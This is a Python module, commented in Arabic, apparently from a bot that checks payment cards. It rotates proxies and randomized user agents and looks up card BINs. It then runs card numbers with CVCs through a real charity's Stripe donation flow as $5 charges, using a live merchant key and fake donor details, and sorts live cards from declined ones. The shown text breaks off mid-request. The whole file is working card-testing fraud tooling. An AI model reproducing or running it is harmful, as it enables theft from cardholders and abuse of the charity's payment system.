import requests
import time
import random
import json
import logging
import re
import base64
import os
import importlib.util
from functools import lru_cache
from cachetools import TTLCache, cached
from requests_toolbelt.multipart.encoder import MultipartEncoder
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import uuid
import threading  # إضافة threading للتحديث التلقائي

# Logging is configured in the main app.py

# إنشاء كاش لمدة ساعة واحدة (3600 ثانية) لنتائج BIN
bin_cache = TTLCache(maxsize=1000, ttl=3600)

# ==================== قائمة BINs المحظورة ====================
BLOCKED_BINS = {
    '402360', '404220', '404420', '404842', '412312', '417005',
    '420870', '420871', '420872', '426397', '427631', '427632',
    '440694', '453980', '454494', '462925', '471395', '471396',
    '485997', '485998', '486099', '486980', '486981', '493728',
    '493875', '512931', '529830', '529831', '531266', '531660',
    '531993', '532750', '535126', '535248', '535249', '539303',
    '539851', '539891', '540406', '552325', '552331'
}

def is_bin_blocked(bin_number):
    """التحقق مما إذا كان BIN موجودًا في القائمة المحظورة"""
    return bin_number in BLOCKED_BINS

# ==================== الاتصال المباشر عبر IP الجهاز ====================

# ==================== إدارة البروكسي لبوابات PayPal ====================
PROXY_FILE = 'proxy.txt'
proxies_list = []
used_proxies = set()
proxy_lock = threading.Lock()

def load_proxies_from_file():
    global proxies_list
    if os.path.exists(PROXY_FILE):
        with open(PROXY_FILE, 'r') as f:
            proxies_list = [line.strip() for line in f if line.strip()]
    return proxies_list

def get_available_proxy(ip_only=False):
    """الحصول على بروكسي غير مستخدم حالياً لضمان عدم تداخل العمال"""
    global proxies_list, used_proxies
    with proxy_lock:
        if not proxies_list:
            load_proxies_from_file()
        
        # فلترة البروكسيات المتاحة
        available = [p for p in proxies_list if p not in used_proxies]
        
        # إذا طلب المستخدم بروكسيات IP فقط (لبوابة برنتري مثلاً)
        if ip_only:
            def is_ip_proxy(p):
                # استخراج الجزء الخاص بالـ IP/Host
                clean = p.split("://")[-1]
                host = clean.split(":")[0] if ":" in clean else clean
                # التحقق إذا كان يتكون من أرقام ونقاط فقط (IP Address)
                return host.replace(".", "").isdigit()
            
            available = [p for p in available if is_ip_proxy(p)]
            
            # إذا لم نجد بروكسيات IP متاحة، نبحث في كل القائمة (حتى المستخدمة) كخيار أخير
            if not available:
                all_ip_proxies = [p for p in proxies_list if is_ip_proxy(p)]
                if all_ip_proxies: return random.choice(all_ip_proxies)
                return None # لا يوجد بروكسيات IP إطلاقاً

        if not available:
            if not proxies_list: return None
            return random.choice(proxies_list)
            
        proxy = random.choice(available)
        used_proxies.add(proxy)
        return proxy

def release_proxy(proxy):
    """تحرير البروكسي بعد الاستخدام"""
    global used_proxies
    with proxy_lock:
        if proxy in used_proxies:
            used_proxies.remove(proxy)

def get_proxy_display_name(proxy_str):
    """تحويل البروكسي إلى شكل مختصر مخفي البيانات (IP:Port) للعرض في رسائل البوت"""
    try:
        if not proxy_str or proxy_str == "Direct": return "Direct Connection"
        clean = proxy_str.split("://")[-1]
        if "@" in clean:
            addr = clean.split("@")[-1]
            return addr
        return clean
    except:
        return "Proxy Connection"

def format_proxy_for_requests(proxy_str):
    """تحويل تنسيق البروكسي إلى تنسيق مكتبة requests مع دعم HTTPS Proxies"""
    try:
        if not proxy_str: return None
        
        # تحديد البروتوكول المطلوب للبروكسي نفسه (HTTP أو HTTPS)
        proxy_proto = "https" if proxy_str.startswith("https://") else "http"
        
        clean_proxy = proxy_str
        if "://" in clean_proxy:
            clean_proxy = clean_proxy.split("://")[1]
            
        # إزالة أي مسافات زائدة
        clean_proxy = clean_proxy.strip()
            
        if "@" in clean_proxy:
            try:
                # دعم صيغة user:pass@ip:port أو ip:port@user:pass
                parts_at = clean_proxy.split("@")
                part1 = parts_at[0].split(":")
                part2 = parts_at[1].split(":")
                
                # logic to distinguish between (ip/host:port) and (user:pass)
                # Usually user:pass comes first or last. 
                # If one part has dots and the other doesn't, or based on digits.
                # A more robust way: check which part looks like a host:port
                def is_host_port(parts):
                    if len(parts) != 2: return False
                    return parts[1].isdigit()

                if is_host_port(part1): # host:port@user:pass
                    ip, port = part1
                    user, pw = part2
                elif is_host_port(part2): # user:pass@host:port
                    user, pw = part1
                    ip, port = part2
                else:
                    # Fallback to original logic if unsure
                    if part1[0].replace('.', '').isdigit():
                        ip, port = part1
                        user, pw = part2
                    else:
                        user, pw = part1
                        ip, port = part2
            except:
                return {"http": f"{proxy_proto}://{clean_proxy}", "https": f"{proxy_proto}://{clean_proxy}"}
        else:
            parts = clean_proxy.split(':')
            if len(parts) == 4:
                # logic to distinguish ip:port:user:pass or user:pass:ip:port
                if parts[1].isdigit() and not parts[3].isdigit(): # host:port:user:pass
                    ip, port, user, pw = parts
                elif parts[3].isdigit() and not parts[1].isdigit(): # user:pass:host:port
                    user, pw, ip, port = parts
                elif parts[0].replace('.', '').isdigit(): # old logic fallback
                    ip, port, user, pw = parts
                else:
                    user, pw, ip, port = parts
            elif len(parts) == 2:
                ip, port = parts
                user, pw = None, None
            else:
                return {"http": f"{proxy_proto}://{clean_proxy}", "https": f"{proxy_proto}://{clean_proxy}"}

        if user and pw:
            formatted = f"http://{user}:{pw}@{ip}:{port}"
        else:
            formatted = f"http://{ip}:{port}"
            
        # نستخدم http دائماً في مفتاح القاموس لتجنب مشاكل مكتبة requests مع الوكيل
        return {"http": formatted, "https": formatted}
        
    except Exception as e:
        logging.error(f"Proxy formatting error: {e}")
    return None

DIRECT_CONNECTION_LABEL = "Device IP"

class StopRequestedError(Exception):
    """يُرفع عند طلب إيقاف الفحص أثناء تنفيذ البوابة"""
    pass

def _check_stop(stop_checker=None):
    if stop_checker and stop_checker():
        raise StopRequestedError("Scan stopped by user")

def get_current_proxy_ip():
    """الحصول على IP الجهاز الحالي مباشرة"""
    return "Direct"
def remove_dead_proxy(proxy):
    """مسح البروكسي الميت من proxy.txt فوراً"""
    global proxies_list, used_proxies
    if not proxy or not os.path.exists(PROXY_FILE):
        return
    try:
        with proxy_lock:
            with open(PROXY_FILE, 'r') as f:
                lines = [l.strip() for l in f if l.strip()]
            if proxy in lines:
                lines.remove(proxy)
                with open(PROXY_FILE, 'w') as f:
                    f.write("\n".join(lines))
                proxies_list = lines
                if proxy in used_proxies:
                    used_proxies.remove(proxy)
                logging.warning(f"[PROXY CLEANUP] Removed dead proxy: {proxy}")
    except Exception as e:
        logging.error(f"Error removing proxy: {e}")
class UserAgentGenerator:
    """Generates realistic user-agent strings"""
    def __init__(self):
        self.chrome_versions = [
            (90, 0, 4430), (91, 0, 4472), (92, 0, 4515),
            (93, 0, 4577), (94, 0, 4606), (95, 0, 4638),
            (96, 0, 4664), (97, 0, 4692), (98, 0, 4758),
            (99, 0, 4844), (100, 0, 4896), (101, 0, 4951),
            (102, 0, 5005), (103, 0, 5060), (104, 0, 5112),
            (105, 0, 5193), (106, 0, 5249), (107, 0, 5304),
            (108, 0, 5359), (109, 0, 5414), (110, 0, 5481),
            (111, 0, 5563), (112, 0, 5615), (113, 0, 5672),
            (114, 0, 5735), (115, 0, 5790), (116, 0, 5845),
            (117, 0, 5938), (118, 0, 5993), (119, 0, 6045),
            (120, 0, 6099), (121, 0, 6155), (122, 0, 6211),
            (123, 0, 6310), (124, 0, 6367), (125, 0, 6422)
        ]
        self.android_versions = [
            (10, 0), (11, 0), (12, 0), (13, 0),
            (9, 0), (8, 1), (8, 0), (7, 1), (7, 0)
        ]
        self.device_models = [
            'SM-G981B', 'SM-G986B', 'SM-G988B',
            'SM-N986B', 'SM-F926B', 'SM-G998B'
        ]
        self.build_numbers = [
            'K', 'RP1A', 'QP1A', 'SP1A',
            'TP1A', 'UP1A', 'VP1A'
        ]

    def generate_chrome_user_agent(self):
        version = random.choice(self.chrome_versions)
        android_version = random.choice(self.android_versions)
        device_model = random.choice(self.device_models)
        build_number = random.choice(self.build_numbers)
        
        return (f'Mozilla/5.0 (Linux; Android {android_version[0]}; {device_model} Build/{build_number}) '
                f'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{version[0]}.{version[1]}.{version[2]} Mobile Safari/537.36')

    def get_random_user_agent(self):
        return self.generate_chrome_user_agent()

user_agent_generator = UserAgentGenerator()

def get_flag_emoji(country_code):
    if not country_code or len(country_code) != 2 or not country_code.isalpha():
        return "🌍"
    return "".join(chr(0x1F1E6 + ord(char) - ord('A')) for char in country_code.upper())

def get_full_country_name(country_code):
    if not country_code or len(country_code) != 2:
        return "N/A"
    try:
        response = requests.get(f"https://restcountries.com/v3.1/alpha/{country_code}", timeout=5)
        response.raise_for_status()
        country_data = response.json()
        if country_data and isinstance(country_data, list) and country_data[0].get('name') and country_data[0]['name'].get('common'):
            return country_data[0]['name']['common']
        return "N/A"
    except:
        return "N/A"

def safe_request(url, method='GET', max_retries=2, **kwargs):
    """دالة آمنة للطلبات مع إعادة المحاولة بدون بروكسي"""
    for attempt in range(max_retries):
        try:
            if method.upper() == 'GET':
                response = requests.get(url, timeout=10, **kwargs)
            else:
                response = requests.post(url, timeout=10, **kwargs)

            if response.status_code == 200:
                return response
            elif attempt < max_retries - 1:
                time.sleep(2)
            else:
                return None
        except Exception as e:
            if attempt < max_retries - 1:
                time.sleep(2)
            else:
                logging.error(f"Request failed after {max_retries} attempts: {e}")
                return None
    return None
bin_cache = TTLCache(maxsize=2000, ttl=3600)
@cached(bin_cache)              # ← دلوقتي الكاش شغال
def get_cached_bin_info(bin_number):
    return get_bin_info(bin_number)

def get_bin_info(card_number):
    """جلب معلومات BIN من API مع تفاصيل أكثر"""
    try:
        bin_number = card_number[:6]
        
        # محاولة جلب المعلومات من bins.antipublic.cc
        try:
            response = safe_request(f"https://bins.antipublic.cc/bins/{bin_number}", method='GET', max_retries=2)
            if response and response.status_code == 200:
                api_url = response.json()
                
                brand = api_url.get("brand") or "Unknown"
                card_type = api_url.get("type") or "Unknown"
                level = api_url.get("level") or "Unknown"
                bank = api_url.get("bank") or "Unknown"
                country_name = api_url.get("country_name") or "Unknown"
                country_code = api_url.get("country") or ""
                country_flag = get_flag_emoji(country_code) if country_code else "🌍"
                
                if level and level not in ("Unknown", "unknown"):
                    bin_format = f"{bin_number} - {brand} - {level} - {card_type}"
                else:
                    bin_format = f"{bin_number} - {brand} - {card_type}"
                
                return {
                    "bin_format": bin_format,
                    "country": f"{country_name} - {country_flag}",
                    "bank": bank,
                    "bin_number": bin_number,
                    "brand": brand,
                    "type": card_type,
                    "category": card_type,
                    "level": level,
                    "country_name": country_name,
                    "country_flag": country_flag,
                    "country_code": country_code
                }
        except Exception as e:
            logging.warning(f"BIN API error for {bin_number}: {e}")
        
        # Backup: استخدام binlist.net
        try:
            headers = {'User-Agent': user_agent_generator.get_random_user_agent()}
            response = safe_request(f'https://lookup.binlist.net/{bin_number}', method='GET', max_retries=2, headers=headers)
            if response and response.status_code == 200:
                data = response.json()
                country_code = data.get('country', {}).get('alpha2', "").upper()
                brand = data.get('scheme', "Unknown").capitalize()
                card_type = data.get('type', "Unknown").capitalize()
                level = data.get('brand', "Unknown")
                bank = data.get('bank', {}).get('name', "Unknown Bank")
                country_name = get_full_country_name(country_code)
                country_flag = get_flag_emoji(country_code)
                
                bin_format = f"{bin_number} - {brand} - {level} - {card_type}"
                
                return {
                    "bin_format": bin_format,
                    "country": f"{country_name} - {country_flag}",
                    "bank": bank,
                    "bin_number": bin_number,
                    "brand": brand,
                    "type": card_type,
                    "category": card_type,
                    "level": level,
                    "country_name": country_name,
                    "country_flag": country_flag,
                    "country_code": country_code
                }
        except Exception as e:
            logging.warning(f"Binlist API error for {bin_number}: {e}")
        
        # إذا فشل كل شيء، نعيد بيانات افتراضية
        return {
            "bin_format": f"{bin_number} - Unknown - Unknown",
            "country": "Unknown - 🌍",
            "bank": "Unknown",
            "bin_number": bin_number,
            "brand": "Unknown",
            "type": "Unknown",
            "category": "Unknown",
            "level": "Unknown",
            "country_name": "Unknown",
            "country_flag": "🌍",
            "country_code": ""
        }
        
    except Exception as e:
        logging.error(f"Critical error in get_bin_info: {e}")
        return {
            "bin_format": f"{card_number[:6]} - Unknown - Unknown",
            "country": "Unknown - 🌍",
            "bank": "Unknown",
            "bin_number": card_number[:6],
            "brand": "Unknown",
            "type": "Unknown",
            "category": "Unknown",
            "level": "Unknown",
            "country_name": "Unknown",
            "country_flag": "🌍",
            "country_code": ""
        }

# ==================== دالة لإنشاء جلسة مباشرة عبر IP الجهاز ====================
def create_session_with_proxy(proxy_str=None):
    """إنشاء جلسة requests مع البروكسي إذا تم توفيره"""
    session = requests.Session()
    
    # تحسينات الاستقرار للبروكسيات السكنية (Montana)
    session.headers.update({
        'Connection': 'keep-alive',
        'Proxy-Connection': 'keep-alive'
    })
    
    # تعطيل فحص الشهادات لجميع الطلبات لضمان السرعة وتجنب أخطاء SSL مع البروكسيات
    session.verify = False
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    if proxy_str:
        proxies = format_proxy_for_requests(proxy_str)
        if proxies:
            session.proxies.update(proxies)

    # تقليل المحاولات عند خطأ 424 للسماح بالتحويل السريع للـ IP المباشر
    # نستخدم total=0 عند وجود بروكسي لضمان الفشل السريع والتحويل للـ Direct
    retry_count = 0 if proxy_str else 2
    retry_strategy = Retry(
        total=retry_count,
        backoff_factor=0.5,
        status_forcelist=[424, 429, 500, 502, 503, 504],
        raise_on_status=True
    )
    adapter = HTTPAdapter(max_retries=retry_strategy)
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    return session

def make_direct_request(method, url, max_retries=3, **kwargs):
    """تنفيذ طلب مباشر عبر IP الجهاز بأسلوب موحد قريب من الكود البسيط الناجح."""
    last_error = None
    for attempt in range(max_retries):
        try:
            headers = dict(kwargs.pop('headers', {}) or {})
            headers.setdefault('User-Agent', user_agent_generator.get_random_user_agent())
            headers.setdefault('Accept', 'application/json, text/plain, */*')
            headers.setdefault('Accept-Encoding', 'gzip, deflate')
            headers.setdefault('Connection', 'close')
            timeout = kwargs.pop('timeout', 30 + (attempt * 5))
            response = requests.request(method, url, headers=headers, timeout=timeout, **kwargs)
            if response.status_code < 500:
                return response
            last_error = requests.HTTPError(f"HTTP {response.status_code} for {url}")
        except Exception as e:
            last_error = e
        if attempt < max_retries - 1:
            time.sleep(min(2 ** attempt, 3))
    if last_error:
        raise last_error
    raise RuntimeError(f"Request failed for {url}")

# ==================== متغيرات التحديث التلقائي لبوابة mejor CHARGE 5$ ====================
CHARITY_STRIPE_CUSTOMER_ID = 'cus_U7k1lxCJXQ0Mwt'  # القيمة الافتراضية
CHARITY_THING_VALUE = '32a47231-0d6d-4c71-bf68-e4157fed6c07'  # القيمة الافتراضية
CHARITY_FINIX_SESSION_KEY = 'FSNzNjODMwMmQtN2QyNi00M2U1LWFjY2EtZWU2YzU5OWIzZDlk'  # القيمة الافتراضية
charity_last_update_time = 0
CHARITY_UPDATE_INTERVAL = 3600  # تحديث كل ساعة
charity_update_in_progress = False
charity_update_thread_running = True
charity_update_thread = None
 
# ==================== دوال التحديث التلقائي لبوابة mejor CHARGE 5$ ====================

def charity_perform_update():
    """تحديث القيم الحيوية لبوابة mejor CHARGE 5$"""
    global CHARITY_STRIPE_CUSTOMER_ID, CHARITY_THING_VALUE, CHARITY_FINIX_SESSION_KEY

    logging.info(f"[CHARITY-UPDATE] بدء تحديث القيم الحيوية لبوابة mejor CHARGE 5$...")

    try:
        # 1. الحصول على finixSessionKey من fraud/sessions
        logging.info(f"[CHARITY-UPDATE] جلب finixSessionKey...")
        headers_fraud = {
            'authority': 'finix.live-payments-api.com',
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'origin': 'https://www.charitystack.com',
            'referer': 'https://www.charitystack.com/',
            'user-agent': user_agent_generator.get_random_user_agent(),
        }
        params_fraud = {'merchant_id': 'MU5mMdk2TjweGbRfjrYmDT9k'}
        
        response_fraud = make_direct_request(
            'GET',
            'https://finix.live-payments-api.com/fraud/sessions',
            max_retries=3,
            headers=headers_fraud,
            params=params_fraud,
            timeout=30
        )
        
        if response_fraud.status_code == 200:
            fraud_data = response_fraud.json()
            if 'id' in fraud_data:
                old_value = CHARITY_FINIX_SESSION_KEY
                CHARITY_FINIX_SESSION_KEY = fraud_data['id']
                logging.info(f"[CHARITY-UPDATE] ✅ تم تحديث finixSessionKey: {old_value[:10]}... -> {CHARITY_FINIX_SESSION_KEY[:10]}...")
            else:
                logging.warning(f"[CHARITY-UPDATE] ⚠️ finixSessionKey not found in response: {fraud_data}")
        else:
            logging.warning(f"[CHARITY-UPDATE] ⚠️ finixSessionKey HTTP {response_fraud.status_code}")
        
        time.sleep(2)
        
        # 2. الحصول على stripeCustomerID من initialize-checkout
        logging.info(f"[CHARITY-UPDATE] جلب stripeCustomerID...")
        headers_init = {
            'authority': 'p9bwh0ya8l.execute-api.us-east-2.amazonaws.com',
            'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/json',
            'origin': 'https://www.charitystack.com',
            'referer': 'https://www.charitystack.com/',
            'user-agent': user_agent_generator.get_random_user_agent(),
        }
        json_init = {'stripeAccountID': 'acct_1QHq9DFMgHnHt7ec'}
        
        response_init = make_direct_request(
            'POST',
            'https://p9bwh0ya8l.execute-api.us-east-2.amazonaws.com/stripe/initialize-checkout',
            max_retries=3,
            headers=headers_init,
            json=json_init,
            timeout=30
        )
        
        if response_init.status_code == 200:
            init_data = response_init.json()
            old_value = CHARITY_STRIPE_CUSTOMER_ID
            if 'stripeCustomerID' in init_data:
                CHARITY_STRIPE_CUSTOMER_ID = init_data['stripeCustomerID']
                logging.info(f"[CHARITY-UPDATE] ✅ تم تحديث stripeCustomerID: {old_value} -> {CHARITY_STRIPE_CUSTOMER_ID}")
            elif 'customer' in init_data and 'id' in init_data['customer']:
                CHARITY_STRIPE_CUSTOMER_ID = init_data['customer']['id']
                logging.info(f"[CHARITY-UPDATE] ✅ تم تحديث stripeCustomerID: {old_value} -> {CHARITY_STRIPE_CUSTOMER_ID}")
            else:
                logging.warning(f"[CHARITY-UPDATE] ⚠️ stripeCustomerID not found in response: {init_data}")
        else:
            logging.warning(f"[CHARITY-UPDATE] ⚠️ stripeCustomerID HTTP {response_init.status_code}")
        
        time.sleep(2)
        
        # 3. الحصول على thing من elements-config
        logging.info(f"[CHARITY-UPDATE] جلب thing value...")
        headers_config = {
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'Referer': 'https://www.charitystack.com/',
            'sec-ch-ua-mobile': '?1',
            'User-Agent': user_agent_generator.get_random_user_agent(),
            'sec-ch-ua-platform': '"Android"',
        }
        params_config = {'elementID': '0c2e534d-f151-46a7-a8b4-4d383e695032'}
        
        response_config = make_direct_request(
            'GET',
            'https://1k0gztb8b2.execute-api.us-east-2.amazonaws.com/elements-config',
            max_retries=3,
            headers=headers_config,
            params=params_config,
            timeout=30
        )
        
        if response_config.status_code == 200:
            config_data = response_config.json()
            old_value = CHARITY_THING_VALUE
            if 'thing' in config_data:
                CHARITY_THING_VALUE = config_data['thing']
                logging.info(f"[CHARITY-UPDATE] ✅ تم تحديث thing: {old_value[:10]}... -> {CHARITY_THING_VALUE[:10]}...")
            elif 'data' in config_data and 'thing' in config_data['data']:
                CHARITY_THING_VALUE = config_data['data']['thing']
                logging.info(f"[CHARITY-UPDATE] ✅ تم تحديث thing: {old_value[:10]}... -> {CHARITY_THING_VALUE[:10]}...")
        
        logging.info(f"[CHARITY-UPDATE] ✅ اكتمل التحديث التلقائي بنجاح")
        return True

    except Exception as e:
        logging.error(f"[CHARITY-UPDATE] ❌ فشل التحديث: {str(e)}")
        return False

def charity_auto_update_loop():
    """دالة تعمل في خلفية منفصلة لتحديث القيم مع تهدئة المحاولات عند الفشل."""
    global charity_last_update_time, charity_update_in_progress, charity_update_thread_running

    logging.info(f"[CHARITY-AUTO] بدء خيط التحديث التلقائي في الخلفية (كل ساعة)")

    while charity_update_thread_running:
        current_time = time.time()

        if current_time - charity_last_update_time >= CHARITY_UPDATE_INTERVAL and not charity_update_in_progress:
            charity_update_in_progress = True
            try:
                logging.info(f"[CHARITY-AUTO] ⏰ حان وقت التحديث التلقائي")
                success = charity_perform_update()
                if success:
                    charity_last_update_time = time.time()
                else:
                    logging.warning(f"[CHARITY-AUTO] فشل التحديث، سيتم إعادة المحاولة بعد 30 ثانية")
                    for _ in range(30):
                        if not charity_update_thread_running:
                            break
                        time.sleep(1)
            except Exception as e:
                logging.error(f"[CHARITY-AUTO] خطأ في التحديث التلقائي: {e}")
                for _ in range(30):
                    if not charity_update_thread_running:
                        break
                    time.sleep(1)
            finally:
                charity_update_in_progress = False

        for _ in range(60):
            if not charity_update_thread_running:
                break
            time.sleep(1)

    logging.info(f"[CHARITY-AUTO] تم إيقاف خيط التحديث التلقائي")

def _charity_initial_update_then_loop():
    """تحديث أولي + الحلقة الدورية — كلهم جوّه نفس الخيط"""
    global charity_last_update_time
    try:
        logging.info("[CHARITY-AUTO] 🔄 تحديث أولي للقيم (في الخلفية)...")
        if charity_perform_update():
            charity_last_update_time = time.time()
            logging.info("[CHARITY-AUTO] ✅ التحديث الأولي اكتمل")
        else:
            logging.warning("[CHARITY-AUTO] فشل التحديث الأولي، سيعاد في الحلقة")
    except Exception as e:
        logging.error(f"[CHARITY-AUTO] فشل التحديث الأولي: {e}")

    # بعد كده، ابدأ الحلقة الدورية (كل ساعة)
    charity_auto_update_loop()


def start_charity_auto_update():
    """يبدأ خيط الخلفية فورًا — بدون أي تأخير في startup البوت"""
    global charity_update_thread_running, charity_update_thread

    if charity_update_thread is not None and charity_update_thread.is_alive():
        logging.info("[CHARITY-AUTO] الخيط شغال بالفعل")
        return

    for thread in threading.enumerate():
        if thread.name == 'charity_auto_update_thread' and thread.is_alive():
            charity_update_thread = thread
            logging.info("[CHARITY-AUTO] الخيط شغال بالفعل")
            return

    charity_update_thread_running = True

    # ✨ ابدأ الخيط فورًا (التحديث الأولي بقى جوّه)
    charity_update_thread = threading.Thread(
        target=_charity_initial_update_then_loop,
        daemon=True,
        name='charity_auto_update_thread',
    )
    charity_update_thread.start()
    logging.info("[CHARITY-AUTO] ✅ تم تشغيل الخيط (بدون تأخير startup)")

# تم تعطيل بدء التحديث التلقائي عند الاستيراد لتفادي تكرار الخيوط
# يجب استدعاء start_charity_auto_update() مرة واحدة فقط من التطبيق الرئيسي.

# ==================== بوابة mejor الجديدة (CharityStack Auth) ====================
def mejor(card_details_string, max_retries=2):
    """
    mejor Gateway - CharityStack Auth
    فحص البطاقات عبر Stripe + CharityStack
    مع تحديث تلقائي للقيم (customerID, thing, finixSessionKey)
    """
    try:
        parts = card_details_string.strip().split('|')
        if len(parts) != 4:
            return {
                'status': 'error',
                'message': "Invalid card format. Expected 'NUMBER|MONTH|YEAR|CVC'.",
                'result_type': 'ERROR',
                'card_info': {}
            }
        
        card_number = parts[0].strip()
        month = parts[1].strip().zfill(2)
        year = parts[2].strip()
        cvv = parts[3].strip()

        # التحقق من BIN المحظور قبل أي شيء
        bin_number = card_number[:6]
        bin_info= get_cached_bin_info(card_number)
        card_info = {
            'scheme': bin_info['brand'],
            'type': bin_info['type'],
            'prepaid': 'N/A',
            'country_code_2_char': bin_info.get('country_code', ''),
            'country_full_name': bin_info['country_name'],
            'country_flag': bin_info['country_flag'],
            'bank_name': bin_info['bank'],
            'level': bin_info['level'],
            'bin_format': bin_info['bin_format']
        }
        
        if is_bin_blocked(bin_number):
            return {
                'status': 'declined',
                'message': 'BIN is blocked',
                'result_type': 'BLOCKED',
                'card_info': card_info,
                'proxy_ip': get_current_proxy_ip()
            }

        # معالجة السنة
        try:
            year_int = int(year)
            if year_int < 100:
                current_year_last_two = time.localtime().tm_year % 100
                if year_int >= current_year_last_two:
                    yy_full = f"20{year_int:02d}"
                else:
                    yy_full = f"20{year_int:02d}"
                yy_short = f"{year_int:02d}"
            else:
                yy_full = str(year_int)
                yy_short = yy_full[-2:]
        except ValueError:
            return {
                'status': 'error',
                'message': "Invalid year format",
                'result_type': 'ERROR',
                'card_info': {}
            }

        # بيانات ثابتة
        postal_code = '10080'
        name = 'Mo mejor'
        email = 'm.mejor2210@gmail.com'
        phone = '+12053718347'
        address = 'New York city'
        city = 'New York'
        region = 'New York'
        amount = 5

        # استخدام القيم المحدثة تلقائياً
        finixSessionKey = CHARITY_FINIX_SESSION_KEY
        thing = CHARITY_THING_VALUE
        stripe_customer_id = CHARITY_STRIPE_CUSTOMER_ID

        user = user_agent_generator.get_random_user_agent()

        time.sleep(random.uniform(1, 2))

        # --- 1. إنشاء Payment Method مع Stripe ---
        headers_stripe = {
            'authority': 'api.stripe.com',
            'accept': 'application/json',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'user-agent': user,
        }

        guid = str(uuid.uuid4())
        muid = str(uuid.uuid4())
        sid = str(uuid.uuid4())
        time_on_page = random.randint(10000, 90000)
        client_session_id = str(uuid.uuid4())

        data_stripe = (f'type=card&billing_details[address][postal_code]={postal_code}'
                       f'&card[number]={card_number}&card[cvc]={cvv}'
                       f'&card[exp_month]={month}&card[exp_year]={yy_short}'
                       f'&guid={guid}&muid={muid}&sid={sid}'
                       f'&payment_user_agent=stripe.js%2Fceeb51e570%3B+stripe-js-v3%2Fceeb51e570%3B+split-card-element'
                       f'&referrer=https%3A%2F%2Fwww.charitystack.com'
                       f'&time_on_page={time_on_page}'
                       f'&client_attribution_metadata[client_session_id]={client_session_id}'
                       f'&client_attribution_metadata[merchant_integration_source]=elements'
                       f'&client_attribution_metadata[merchant_integration_subtype]=split-card-element'
                       f'&client_attribution_metadata[merchant_integration_version]=2017'
                       f'&key=pk_live_51Lb9EUFFzBBowpWlE2Xs4YOVtWnwtnKn922MCAT9Mu1uKZFf5hCKh65fSgotTolYZ0nCD9Ld2qwhKO3fodg60cW200o0jfz0Ga'
                       f'&_stripe_account=acct_1QHq9DFMgHnHt7ec'
                       f'&_stripe_version=2025-09-30.clover')

        stripe_pm_id = None
        max_stripe_attempts = max_retries + 3  # 5 محاولات افتراضياً

        for stripe_attempt in range(max_stripe_attempts):
            try:
                response_stripe = make_direct_request(
                    'POST',
                    'https://api.stripe.com/v1/payment_methods',
                    max_retries=3,
                    headers=headers_stripe,
                    data=data_stripe,
                    timeout=30
                )

                if response_stripe.status_code == 200:
                    stripe_json = response_stripe.json()
                    if 'id' in stripe_json:
                        stripe_pm_id = stripe_json['id']
                        logging.info(f"[mejor] Stripe PM created: {stripe_pm_id}")
                        break
                else:
                    # تحليل خطأ Stripe
                    try:
                        stripe_err = response_stripe.json()
                        err_msg = stripe_err.get('error', {}).get('message', 'Unknown Stripe Error')
                        err_code = stripe_err.get('error', {}).get('code', '')
                        err_decline = stripe_err.get('error', {}).get('decline_code', '')

                        # إذا كان الخطأ من البطاقة نفسها (ليس خطأ اتصال)
                        if err_code in ('incorrect_number', 'invalid_number'):
                            return {
                                'status': 'declined',
                                'message': err_msg,
                                'result_type': 'DECLINED',
                                'card_info': card_info,
                                'proxy_ip': get_current_proxy_ip()
                            }
                        if err_code == 'card_declined':
                            return {
                                'status': 'declined',
                                'message': err_msg,
                                'result_type': 'DECLINED',
                                'card_info': card_info,
                                'proxy_ip': get_current_proxy_ip()
                            }
                        if err_code == 'invalid_expiry_year' or err_code == 'invalid_expiry_month':
                            return {
                                'status': 'declined',
                                'message': err_msg,
                                'result_type': 'DECLINED',
                                'card_info': card_info,
                                'proxy_ip': get_current_proxy_ip()
                            }
                    except Exception:
                        pass

                if stripe_attempt < max_stripe_attempts - 1:
                    time.sleep(random.uniform(2, 4))

            except Exception as e:
                logging.error(f"[mejor] Stripe attempt {stripe_attempt+1} failed: {e}")
                if stripe_attempt < max_stripe_attempts - 1:
                    time.sleep(random.uniform(2, 4))
                continue

        if not stripe_pm_id:
            return {
                'status': 'error',
                'message': 'Failed to create Stripe payment method',
                'result_type': 'ERROR',
                'card_info': card_info,
                'proxy_ip': get_current_proxy_ip()
            }

        time.sleep(random.uniform(1, 2))

        # --- 2. إرسال الدفع إلى CharityStack ---
        headers_charity = {
            'authority': 'w5vx3lwxhb.execute-api.us-east-2.amazonaws.com',
            'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/json',
            'origin': 'https://www.charitystack.com',
            'referer': 'https://www.charitystack.com/',
            'user-agent': user,
        }

        new_uuid = str(uuid.uuid4())

        json_data = {
            'paymentProcessor': 'STRIPE',
            'stripeAccountID': 'acct_1QHq9DFMgHnHt7ec',
            'customerID': stripe_customer_id,
            'paymentMethod': {
                'id': stripe_pm_id,
                'object': 'payment_method',
                'allow_redisplay': 'unspecified',
                'billing_details': {
                    'address': {
                        'city': None,
                        'country': None,
                        'line1': None,
                        'line2': None,
                        'postal_code': postal_code,
                        'state': None,
                    },
                    'email': None,
                    'name': None,
                    'phone': None,
                    'tax_id': None,
                },
                'card': {
                    'brand': 'visa',
                    'checks': {
                        'address_line1_check': None,
                        'address_postal_code_check': None,
                        'cvc_check': None,
                    },
                    'country': 'US',
                    'display_brand': 'visa',
                    'exp_month': int(month),
                    'exp_year': int(yy_full),
                    'funding': 'credit',
                    'generated_from': None,
                    'last4': card_number[-4:],
                    'networks': {
                        'available': ['visa'],
                        'preferred': None,
                    },
                    'regulated_status': 'regulated',
                    'three_d_secure_usage': {'supported': True},
                    'wallet': None,
                },
                'created': int(time.time()),
                'customer': None,
                'customer_account': None,
                'livemode': True,
                'radar_options': {},
                'type': 'card',
            },
            'amount': amount,
            'email': email,
            'orgName': '',
            'uuid': new_uuid,
